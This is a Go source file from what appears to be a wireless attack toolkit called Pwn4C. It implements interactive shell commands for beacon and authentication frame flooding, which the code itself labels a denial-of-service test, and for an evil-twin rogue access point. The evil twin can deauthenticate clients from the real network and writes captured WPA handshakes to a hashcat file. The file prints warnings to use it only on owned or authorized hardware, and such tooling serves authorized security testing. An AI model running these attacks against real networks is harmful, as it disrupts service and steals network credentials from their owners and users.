package console

import (
	"context"
	"fmt"
	"net"
	"strconv"
	"strings"
	"time"

	"github.com/3lyly0/Pwn4C/internal/drone"
)

func (s *shellState) doFlood() {
	kind := "beacon"
	fmt.Print("[*] Flood type — [b]eacon or [a]uth (empty = beacon): ")
	v, err := s.readLine()
	if err != nil {
		return
	}
	if strings.HasPrefix(strings.ToLower(strings.TrimSpace(v)), "a") {
		kind = "auth"
	}

	channel := 6
	bssid := ""
	if s.selected != nil {
		channel = s.selected.channel
		bssid = s.selected.bssid
	}
	fmt.Printf("[*] Channel to flood (empty = %d): ", channel)
	v, err = s.readLine()
	if err != nil {
		return
	}
	if v = strings.TrimSpace(v); v != "" {
		if ch, err := strconv.Atoi(v); err == nil && ch >= 1 && ch <= 13 {
			channel = ch
		} else {
			fmt.Println("[!] Invalid channel — staying on", channel)
		}
	}

	count := 1000
	if kind == "auth" {
		count = 500
	}
	fmt.Printf("[*] Frames to send (empty = %d, 0 = until Ctrl+C): ", count)
	v, err = s.readLine()
	if err != nil {
		return
	}
	if v = strings.TrimSpace(v); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n >= 0 && n <= 10_000_000 {
			count = n
		} else {
			fmt.Printf("[!] Invalid count — using %d.\n", count)
		}
	}

	if kind == "auth" {
		if bssid == "" {
			fmt.Print("[*] Target AP BSSID: ")
			v, err = s.readLine()
			if err != nil {
				return
			}
			bssid = strings.TrimSpace(v)
		}
		if _, err := net.ParseMAC(bssid); err != nil {
			fmt.Printf("[!] Invalid BSSID %q.\n", bssid)
			return
		}
		fmt.Println("[!] This is a denial-of-service test: it fills the AP's")
		fmt.Println("    authentication state table. Only run it against hardware you own.")
	}

	opts := drone.DefaultFrameOptions()
	opts.Channel = channel

	var build func(i int) (string, error)
	label := "beacon"
	if kind == "auth" {
		label = "authentication"
		build = func(i int) (string, error) {
			return drone.BuildAuthFrame(drone.AuthParams{
				BSSID:   bssid,
				Client:  drone.RandomMAC(),
				Seq:     uint16(i & 0x0fff),
				Options: opts,
			})
		}
	} else {
		build = func(i int) (string, error) {
			return drone.BuildBeaconFrame(drone.BeaconParams{
				BSSID:   drone.RandomMAC(),
				SSID:    drone.RandomSSID(),
				Seq:     uint16(i & 0x0fff),
				Options: opts,
			})
		}
	}

	st, err := s.client.GetStatus(context.Background())
	if err != nil {
		fmt.Printf("[!] %v\n", err)
		return
	}

	weStarted := false
	if !st.MonitorActive {
		if err := s.client.StartMonitor(context.Background(), channel); err != nil {
			fmt.Printf("[!] Failed to enter monitor mode: %v\n", err)
			return
		}
		weStarted = true
	} else if st.Channel != channel {
		if err := s.client.SetChannel(context.Background(), channel); err != nil {
			fmt.Printf("[!] Failed to switch channel: %v\n", err)
			return
		}
	}
	if err := s.client.SetFilter(context.Background(), false, ""); err != nil {
		fmt.Printf("[!] Warning: failed to clear the frame filter: %v\n", err)
	}

	sent, failed, err := s.ops.RunFlood(s.client, FloodJob{
		Label:   label,
		Channel: channel,
		Total:   count,
		Rate:    1,
		Build:   build,
	})

	if weStarted {
		s.stopMonitorQuietly()
	}

	fmt.Println()
	fmt.Printf("[+] Injection: %d %s frame(s) on air, %d dropped\n", sent, label, failed)
	if err != nil {
		fmt.Printf("[!] %v\n", err)
	}
}

// doEvilTwin twins the selected network (or a real AP the operator identifies)
// and captures what its clients send it. It reuses the CLI's session runner so
// the shell and `pwn4c eviltwin` behave identically: same monitor ownership
// rules, same handshake polling, same hashcat output.
func (s *shellState) doEvilTwin() {
	channel := 6
	bssid := ""
	ssid := ""

	if s.selected != nil {
		channel = s.selected.channel
		bssid = s.selected.bssid
		ssid = s.selected.ssid
		fmt.Printf("[*] Twinning %s (BSSID %s, ch%d).\n",
			ssid, s.selected.bssid, s.selected.channel)
	} else {
		fmt.Println("[*] No network selected — the twin needs the real AP's identity.")
		fmt.Print("[*] Real AP BSSID: ")
		v, err := s.readLine()
		if err != nil {
			return
		}
		bssid = strings.TrimSpace(v)
		fmt.Print("[*] SSID the twin advertises: ")
		v, err = s.readLine()
		if err != nil {
			return
		}
		ssid = strings.TrimSpace(v)
		fmt.Print("[*] Channel of the real AP (empty = 6): ")
		v, err = s.readLine()
		if err != nil {
			return
		}
		if v = strings.TrimSpace(v); v != "" {
			if ch, err := strconv.Atoi(v); err == nil && ch >= 1 && ch <= 13 {
				channel = ch
			} else {
				fmt.Println("[!] Invalid channel — staying on 6.")
			}
		}
	}

	// The same validation the CLI runs before it opens a connection: fail
	// here, with the reason, instead of half-way through the session.
	if err := drone.ValidateRogueAPParams(drone.RogueAPParams{
		SSID:       ssid,
		BSSID:      bssid,
		Channel:    channel,
		Passphrase: "",
	}); err != nil {
		fmt.Printf("[!] %v\n", err)
		return
	}

	fmt.Printf("[!] The twin impersonates %s. Only use it on networks you own\n", bssid)
	fmt.Println("    or are explicitly authorized to test.")

	fmt.Print("[*] WPA2 passphrase for the twin (hidden input; empty = open twin): ")
	passphrase, err := s.readPassword()
	if err != nil {
		fmt.Printf("[!] %v\n", err)
		return
	}
	// Never trim: a passphrase may legitimately contain spaces.
	if passphrase != "" && (len(passphrase) < 8 || len(passphrase) > 63) {
		fmt.Println("[!] passphrase must be 8-63 characters (or empty for an open AP)")
		return
	}

	hidden := s.askYN("[*] Hide the twin's SSID?", false)

	kick := s.askYN("[*] Deauth clients off the real AP so they rescan?", false)

	duration := 0
	fmt.Print("[*] Stop after N seconds (empty = until Ctrl+C): ")
	v, err := s.readLine()
	if err != nil {
		return
	}
	if v = strings.TrimSpace(v); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 && n <= 86_400 {
			duration = n
		} else {
			fmt.Println("[!] Invalid duration — running until Ctrl+C.")
		}
	}

	fmt.Print("[*] Output file (empty = eviltwin.hc22000): ")
	v, err = s.readLine()
	if err != nil {
		return
	}
	outPath := strings.TrimSpace(v)
	if outPath == "" {
		outPath = "eviltwin.hc22000"
	}

	units, sessionErr := s.ops.RunEvilTwin(s.client, TwinJob{
		SSID:       ssid,
		BSSID:      bssid,
		Channel:    channel,
		Passphrase: passphrase,
		Hidden:     hidden,
		Kick:       kick,
		KickCount:  8,
		Duration:   time.Duration(duration) * time.Second,
	})
	// runEvilTwinSession stops the twin and any monitor it started; a session
	// the operator already had running stays up.

	if len(units) > 0 {
		if err := s.ops.WriteHarvest(units, outPath); err != nil {
			fmt.Printf("[!] %v\n", err)
		}
	} else {
		fmt.Println("[!] No handshake captured.")
		s.ops.PrintEvilTwinHints(passphrase != "")
	}
	if sessionErr != nil {
		fmt.Printf("[!] %v\n", sessionErr)
	}
}
